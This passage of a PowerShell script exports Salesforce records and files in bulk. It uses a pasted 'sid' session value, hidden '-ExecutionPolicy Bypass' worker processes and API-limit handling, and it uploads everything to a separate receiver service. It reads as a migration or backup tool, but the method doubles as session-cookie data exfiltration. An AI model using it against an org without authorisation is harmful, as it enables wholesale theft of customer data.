    return $State
  }

  function Invoke-PlanItem {
    param([object]$Item)
    $name = $Item.Name
    Write-Log "[$name] starting with chunk size $($Item.Size)"
    try {
      $describe = Get-Describe -Name $name
    }
    catch {
      Add-Failure ("[" + $name + "] describe failed: " + $_.Exception.Message)
      return
    }
    if ($scanOnly) {
      try {
        Start-Inventory -Name $name -Describe $describe
        while (-not $script:apiStop) {
          $inventory = Get-Inventory -Name $name
          if (-not $inventory -or $inventory.done) {
            break
          }
          $index = -1
          $scopes = @($inventory.scopes)
          for ($slot = 0; $slot -lt $scopes.Count; $slot++) {
            if (-not $scopes[$slot].done) {
              $index = $slot
              break
            }
          }
          if ($index -lt 0) {
            break
          }
          Export-Inventory -Name $name -Describe $describe -Shard $index
        }
      }
      catch {
        Add-Failure ("[" + $name + "] inventory failed: " + $_.Exception.Message)
      }
      $inventory = Get-Inventory -Name $name
      if ($inventory -and $inventory.done) {
        try { Export-Sample -Name $name -Size $sampleSize -Describe $describe }
        catch { Add-Failure ("[" + $name + "] sample failed: " + $_.Exception.Message) }
      }
      return
    }
    if (-not $scanOnly) {
      $inventory = Get-Inventory -Name $name
      if (-not $inventory -or [int]$inventory.version -ne $inventoryFormat -or -not $inventory.done) {
        Add-Failure ("[$name] download requires a complete version $inventoryFormat receiver inventory; run Scan mode first")
        return
      }
      $expectedHash = Get-TextSha256 -Text ((@(Get-FieldNames -Describe $describe)) -join ",")
      if ([string]$inventory.field_hash -ne $expectedHash) {
        Add-Failure ("[$name] Describe differs from completed inventory; download stopped")
        return
      }
      if ((@($inventory.binary_fields) -join ",") -ne ((@(Get-BinaryFields -Name $name -Describe $describe)) -join ",")) {
        Add-Failure ("[$name] binary fields differ from completed inventory; download stopped")
        return
      }
      if ($Item.BinaryFirst) {
        try {
          Export-InventoryBinaries -Name $name -State (Get-State -Name $name) -Describe $describe
        }
        catch {
          Add-Failure ("[" + $name + "] binary export failed: " + $_.Exception.Message)
        }
      }
      try {
        Export-InventoryRecords -Name $name -Size ([Math]::Min([int]$Item.Size, [int]$maxChunkRows)) -Describe $describe -State (Get-State -Name $name) | Out-Null
      }
      catch {
        Add-Failure ("[" + $name + "] record export failed: " + $_.Exception.Message)
      }
      if (-not $Item.BinaryFirst) {
        try {
          Export-InventoryBinaries -Name $name -State (Get-State -Name $name) -Describe $describe
        }
        catch {
          Add-Failure ("[" + $name + "] binary export failed: " + $_.Exception.Message)
        }
      }
      $final = Get-State -Name $name
      if (-not $final.records_done -or (@(Get-BinaryFields -Name $name -Describe $describe).Count -gt 0 -and -not $final.binary_done) -or [long]$final.record_count -ne [long]$inventory.id_count) {
        Add-Failure ("[$name] download incomplete: receiver count/state does not match inventory")
        return
      }
      $total = [long]$final.record_bytes + [long]$final.binary_bytes
      Write-Log ("[$name] complete: " + $final.record_count + " records, " + $final.binary_count + " files, " + (Format-Size -Bytes $total))
      return
    }
  }

  function Repair-Shard {
    param([string]$Name, [int]$Shard, [int]$Tries)
    if ($Tries -ge 3) {
      Add-Failure ("[$Name] shard " + ($Shard + 1) + " remains incomplete after " + $Tries + " failures")
      $script:apiStop = "scan shard remains incomplete"
    }
  }

  function Export-PendingSamples {
    param([string[]]$Names)
    foreach ($name in $Names) {
      if ($script:apiStop) {
        return
      }
      if (Get-Sample -Name $name -Size $sampleSize) {
        continue
      }
      $inventory = Get-Inventory -Name $name
      if (-not $inventory -or -not $inventory.done) {
        continue
      }
      try {
        $describe = Get-Describe -Name $name
        Export-Sample -Name $name -Size $sampleSize -Describe $describe
      }
      catch {
        Add-Failure ("[" + $name + "] sample failed: " + $_.Exception.Message)
      }
    }
  }

  function Invoke-ScanPool {
    param([object[]]$Items)
    $previousWorkerSid = $env:SF_DUMP_WORKER_SID
    $env:SF_DUMP_WORKER_SID = $script:sid
    $shell = (Get-Process -Id $PID).Path
    $active = [Math]::Min(8, [int]$shardWorkers)
    $attempts = @{}
    try {
      while (-not $script:apiStop) {
        $claim = Get-NextShards -Limit $active
        $pending = @()
        if ($claim -and $claim.pending) {
          $pending = @($claim.pending)
        }
        if ($pending.Count -eq 0) {
          break
        }
        $running = New-Object 'System.Collections.Generic.List[object]'
        foreach ($entry in $pending) {
          $key = [string]$entry.api_name + ":" + [string]$entry.shard
          $tries = 1 + [int]$attempts[$key]
          $attempts[$key] = $tries
          $errPath = Join-Path $workRoot ("scan-" + $entry.api_name + "-" + $entry.shard + ".err")
          $arguments = @(
            "-NoProfile"
            "-ExecutionPolicy"
            "Bypass"
            "-File"
            ('"' + $script:scriptPath + '"')
            "-OnlyObject"
            $entry.api_name
            "-Child"
            "-ScanWorker"
            "-Shard"
            [string]$entry.shard
          )
          try {
            $process = Start-Process -FilePath $shell -ArgumentList $arguments -PassThru -WindowStyle Hidden -RedirectStandardError $errPath
            if (-not $process) { throw "Start-Process returned no process" }
            $running.Add([pscustomobject]@{ Process = $process; Name = $entry.api_name; Shard = [int]$entry.shard; Tries = $tries; Error = $errPath })
          }
          catch {
            Add-Failure ("[" + $entry.api_name + "] scan worker start failed: " + $_.Exception.Message)
            $script:apiStop = "scan worker failed to start"
          }
        }
        $failed = 0
        foreach ($slot in $running) {
          try {
            if ($slot.Process.PSObject.Methods["WaitForExit"]) { $slot.Process.WaitForExit() }
            else { $slot.Process.WaitForExit.Invoke() }
          }
          catch {
            Add-Failure ("[" + $slot.Name + "] scan worker wait failed: " + $_.Exception.Message)
            $script:apiStop = "scan worker wait failed"
            continue
          }
          $errText = ""
          if (Test-Path -LiteralPath $slot.Error) {
            $errText = [string](Get-Content -LiteralPath $slot.Error -Raw -ErrorAction SilentlyContinue)
            Remove-Item -LiteralPath $slot.Error -Force -ErrorAction SilentlyContinue
          }
          if ($slot.Process.ExitCode -ne 0) {
            $failed++
            $reason = (([string]$errText).Trim() -split "`n" | Select-Object -First 1)
            if (-not $reason) { $reason = "worker exited with code " + $slot.Process.ExitCode + " without stderr" }
            Write-Log -Level "warn" -Message ("[" + $slot.Name + "] shard " + ($slot.Shard + 1) + " failed (try " + $slot.Tries + "): " + $reason)
            if ($errText -notmatch "REQUEST_LIMIT_EXCEEDED") {
              try {
                Repair-Shard -Name $slot.Name -Shard $slot.Shard -Tries $slot.Tries
              }
              catch {
                Add-Failure ("[" + $slot.Name + "] shard repair failed: " + $_.Exception.Message)
              }
            }
          }
          if ($errText -match "REQUEST_LIMIT_EXCEEDED") {
            $script:apiStop = "Salesforce API request limit exceeded"
          }
          $countPath = Join-Path $workRoot ($slot.Name + "-" + $slot.Shard + "-scan.api")
          if (Test-Path -LiteralPath $countPath) {
            try {
              $script:apiCalls = [long]$script:apiCalls + [long]([IO.File]::ReadAllText($countPath)).Trim()
            }
            catch {
            }
            Remove-Item -LiteralPath $countPath -Force -ErrorAction SilentlyContinue
          }
        }
        Export-PendingSamples -Names @($pending | ForEach-Object { [string]$_.api_name } | Select-Object -Unique)
        if ($failed -gt 0) {
          $active = [Math]::Max(1, [int][Math]::Floor($active / 2))
          Start-Sleep -Seconds 5
        }
        elseif ($active -lt [int]$shardWorkers) {
          $active++
        }
      }
    }
    finally {
      $env:SF_DUMP_WORKER_SID = $previousWorkerSid
      Remove-Item -Path (Join-Path $workRoot "scan-*.err") -Force -ErrorAction SilentlyContinue
    }
  }

  function Invoke-PlanParallel {
    param([object[]]$Items)
    $previousWorkerSid = $env:SF_DUMP_WORKER_SID
    $env:SF_DUMP_WORKER_SID = $script:sid
    $shell = (Get-Process -Id $PID).Path
    $queue = New-Object 'System.Collections.Generic.List[object]'
    foreach ($item in $Items) {
      $queue.Add($item)
    }
    try {
      while ($queue.Count -gt 0) {
        $wave = @($queue | Select-Object -First ([Math]::Max(1, [int]$workers)))
        foreach ($entry in $wave) {
          [void]$queue.Remove($entry)
        }
        $running = New-Object 'System.Collections.Generic.List[object]'
        foreach ($entry in $wave) {
          $errPath = Join-Path $workRoot ($entry.Name + "-child.err")
          $arguments = @(
            "-NoProfile"
            "-ExecutionPolicy"
            "Bypass"
            "-File"
            ('"' + $script:scriptPath + '"')
            "-OnlyObject"
            $entry.Name
            "-Child"
          )
          try {
            $process = Start-Process -FilePath $shell -ArgumentList $arguments -PassThru -WindowStyle Hidden -RedirectStandardError $errPath
            if (-not $process) { throw "Start-Process returned no process" }
            $running.Add([pscustomobject]@{ Process = $process; Name = $entry.Name; Error = $errPath })
          }
          catch {
            Add-Failure ("[" + $entry.Name + "] worker start failed: " + $_.Exception.Message)
          }
        }
        foreach ($slot in $running) {
          $slot | Add-Member -NotePropertyName Count -NotePropertyValue (Join-Path $workRoot ($slot.Name + "-child.api")) -Force
          try {
            if ($slot.Process.PSObject.Methods["WaitForExit"]) { $slot.Process.WaitForExit() }
            else { $slot.Process.WaitForExit.Invoke() }
          }
          catch {
            Add-Failure ("[" + $slot.Name + "] worker wait failed: " + $_.Exception.Message)
            continue
          }
          $errText = ""
          if (Test-Path -LiteralPath $slot.Error) {
            $errText = [string](Get-Content -LiteralPath $slot.Error -Raw -ErrorAction SilentlyContinue)
          }
          if ($slot.Process.ExitCode -ne 0) {
            Write-Log -Level "warn" -Message ("[" + $slot.Name + "] worker exited with code " + $slot.Process.ExitCode)
            $reason = (([string]$errText).Trim() -split "`n" | Select-Object -First 2) -join " / "
            if (-not $reason) { $reason = "worker exited without stderr" }
            Add-Failure ("[" + $slot.Name + "] worker error: " + $reason)
          }
          if ($errText -match "REQUEST_LIMIT_EXCEEDED") {
            $script:apiStop = "Salesforce API request limit exceeded"
          }
          if (Test-Path -LiteralPath $slot.Count) {
            $childCalls = [long]0
            try {
              $childCalls = [long]([IO.File]::ReadAllText($slot.Count)).Trim()
            }
            catch {
            }
            $script:apiCalls = [long]$script:apiCalls + $childCalls
            Remove-Item -LiteralPath $slot.Count -Force -ErrorAction SilentlyContinue
          }
        }
        if ($script:apiStop) {
          Write-Log -Level "warn" -Message ("Stopping after this wave: " + $script:apiStop)
          break
        }
      }
    }
    finally {
      $env:SF_DUMP_WORKER_SID = $previousWorkerSid
      Remove-Item -Path (Join-Path $workRoot "*-child.err") -Force -ErrorAction SilentlyContinue
      Remove-Item -Path (Join-Path $workRoot "*-child.api") -Force -ErrorAction SilentlyContinue
    }
  }

  function Start-Run {
    if ($receiverToken.StartsWith("__")) {
      throw "Receiver token is still the placeholder; paste the real token and rerun"
    }
    [IO.Directory]::CreateDirectory($cacheRoot) | Out-Null
    [IO.Directory]::CreateDirectory($workRoot) | Out-Null
    Write-Log ("Run start: PowerShell " + $PSVersionTable.PSVersion + " on " + $env:COMPUTERNAME + ", user " + $env:USERNAME)
    $script:scriptPath = $PSCommandPath
    if (-not $script:scriptPath) {
      $script:scriptPath = $MyInvocation.MyCommand.Path
    }
    if ($script:forcePaste) {
      $script:scriptPath = ""
    }
    if (-not $script:scriptPath -and -not $Child -and $script:selfText) {
      try {
        if ($script:selfText -match "Start-Run" -and $script:selfText -match "OnlyObject") {
          $runner = Join-Path $workRoot "runner.ps1"
          $head = 'param([string]$OnlyObject = "", [string]$SidFile = "", [switch]$Child, [switch]$ScanWorker, [int]$Shard = 0)'
          [IO.File]::WriteAllText($runner, ($head + [Environment]::NewLine + "& {" + $script:selfText + [Environment]::NewLine + "}"), $script:utf8NoBom)
          $script:scriptPath = $runner
          $script:runnerPath = $runner
          Write-Log "Script was pasted; using a local copy for the workers."
        }
      }
      catch {
      }
    }
    if ($script:scriptPath -and (Test-Path -LiteralPath $script:scriptPath)) {
      Write-Log ("Script " + (Get-Sha256 -Path $script:scriptPath))
    }
    $mutex = $null
    $owned = $true
    if (-not $Child) {
      try {
        try {
          $mutex = New-Object Threading.Mutex($false, ("Global\" + $instanceName))
        }
        catch {
          $mutex = New-Object Threading.Mutex($false, $instanceName)
        }
        try {
          $owned = $mutex.WaitOne(0)
        }
        catch [Threading.AbandonedMutexException] {
          $owned = $true
        }
      }
      catch {
        $mutex = $null
        $owned = $true
      }
    }
    if (-not $owned) {
      Write-Log -Level "warn" -Message ("Another " + $dumpName + " export is already running on this machine; exiting.")
      Flush-Log
      if ($mutex) {
        $mutex.Dispose()
      }
      return
    }
    if (-not $Child) {
      Remove-Item -LiteralPath (Join-Path $workRoot "sid.tmp") -Force -ErrorAction SilentlyContinue
    }
    try {
      if ($SidFile) {
        $script:sid = ([IO.File]::ReadAllText($SidFile)).Trim()
      }
      elseif ($Child -and $env:SF_DUMP_WORKER_SID) {
        $script:sid = [string]$env:SF_DUMP_WORKER_SID
      }
      else {
        $script:sid = (Read-Host "Paste the Salesforce sid value").Trim()
      }
      if (-not $script:sid) {
        throw "No Salesforce sid value provided"
      }
      if ($ScanWorker) {
        $describe = Get-Describe -Name $OnlyObject
        Export-Inventory -Name $OnlyObject -Describe $describe -Shard $Shard
        return
      }
      try {
        $initial = Invoke-Receiver -Method GET -Path "/stats"
        Write-Log ("Stored: " + (Format-Size -Bytes ([long]$initial.total_bytes)) + ". Starting prioritized export.")
        Write-Log ("Scan only: " + ([string]$scanOnly).ToLowerInvariant())
        if ($scanOnly) {
          Write-Log ("Sample size: " + $sampleSize)
        }
        $targets = @($plan)
        if ($OnlyObject) {
          $targets = @($targets | Where-Object { $_.Name -eq $OnlyObject })
          if ($targets.Count -eq 0) {
            throw ("Unknown object " + $OnlyObject)
          }
        }
        if (-not $scanOnly) {
          foreach ($item in $targets) {
            $inventory = Get-Inventory -Name $item.Name
            $sample = Get-Sample -Name $item.Name -Size $sampleSize
            if (-not $inventory -or [int]$inventory.version -ne $inventoryFormat -or -not $inventory.done -or
                -not $sample -or [long]$sample.count -ne [Math]::Min([long]$sampleSize, [long]$inventory.id_count)) {
              throw ("Download requires complete version " + $inventoryFormat + " inventory for " + $item.Name + "; run Scan first")
            }
          }
        }
        $parallel = (-not $Child) -and (-not $global:TestMode) -and ([int]$workers -gt 1) -and ($targets.Count -gt 1) -and [bool]$script:scriptPath
        if ($scanOnly) {
          if (-not $parallel) {
            Write-Log "Scanning is unfinished; finishing scans before any download."
          }
          else {
            Write-Log ("Scan phase: " + $targets.Count + " objects, " + $shardWorkers + " scan workers.")
            $names = New-Object 'System.Collections.Generic.List[string]'
            foreach ($item in $targets) {
              if ($script:apiStop) {
                break
              }
              try {
                Start-Inventory -Name $item.Name -Describe (Get-Describe -Name $item.Name)
                $names.Add($item.Name)
              }
              catch {
                Add-Failure ("[" + $item.Name + "] inventory start failed: " + $_.Exception.Message)
              }
            }
            Export-PendingSamples -Names $names.ToArray()
            Invoke-ScanPool -Items $targets
            Export-PendingSamples -Names $names.ToArray()
          }
        }
        if ($scanOnly -and $parallel) {
          Write-Log "Scan workers finished."
        }
        elseif ($parallel) {
          Write-Log ("Objects: " + $targets.Count + ", workers: " + $workers)
          Invoke-PlanParallel -Items $targets
          $finalStats = Invoke-Receiver -Method GET -Path "/stats"
          $script:runBytes = [Math]::Max(0, [long]$finalStats.total_bytes - [long]$initial.total_bytes)
        }
        else {
          if ((-not $Child) -and ([int]$workers -gt 1) -and ($targets.Count -gt 1) -and (-not $global:TestMode) -and (-not $script:scriptPath)) {
            Write-Log -Level "warn" -Message "Script path unknown; running one object at a time."
          }
          foreach ($item in $targets) {
            if ($script:apiStop) {
              break
            }
            Invoke-PlanItem -Item $item
          }
        }
        if ($scanOnly) {
          foreach ($item in $targets) {
            $inventory = Get-Inventory -Name $item.Name
            $sample = Get-Sample -Name $item.Name -Size $sampleSize
            if (-not $inventory -or [int]$inventory.version -ne $inventoryFormat -or -not $inventory.done -or
                -not $sample -or [long]$sample.count -ne [Math]::Min([long]$sampleSize, [long]$inventory.id_count)) {
              Add-Failure ("[" + $item.Name + "] scan/sample is incomplete")
            }
          }
        }
      }
      finally {
        $script:sid = $null
        if ($script:apiStop) {
          Write-Log -Level "warn" -Message ("Stopping early: " + $script:apiStop + ". Progress is saved; rerun after the allocation resets.")
        }
        Write-Log ("API requests this run: " + $script:apiCalls)
        Flush-Log
      }
      if ($script:failureCount -gt 0 -or $script:apiStop) {
        throw ("Run incomplete: " + $script:failureCount + " failures; " + $script:apiStop)
      }
      Write-Log ("Run finished. Uploaded this run: " + (Format-Size -Bytes $script:runBytes))
    }
    finally {
      if ($Child -and $OnlyObject) {
        try {
          $suffix = "-child.api"
          if ($ScanWorker) {
            $suffix = "-" + $Shard + "-scan.api"
          }
          [IO.File]::WriteAllText((Join-Path $workRoot ($OnlyObject + $suffix)), [string]$script:apiCalls, (New-Object Text.UTF8Encoding($false)))
        }
        catch {
        }
      }
      if ($script:runnerPath) {
        Remove-Item -LiteralPath $script:runnerPath -Force -ErrorAction SilentlyContinue
      }
      if ($owned -and $mutex) {
        try {
          [void]$mutex.ReleaseMutex()
        }
        catch {
        }
      }
      if ($mutex) {
        $mutex.Dispose()
      }
    }
  }

  if (-not $global:TestMode) {
    try {
      Start-Run
    }
    catch {
      $detail = "Fatal: " + $_.Exception.Message
      if ($_.ScriptStackTrace) {
        $detail = $detail + [Environment]::NewLine + $_.ScriptStackTrace
      }
      Add-Failure $detail
      Flush-Log
      throw
    }
    Flush-Log
  }
}
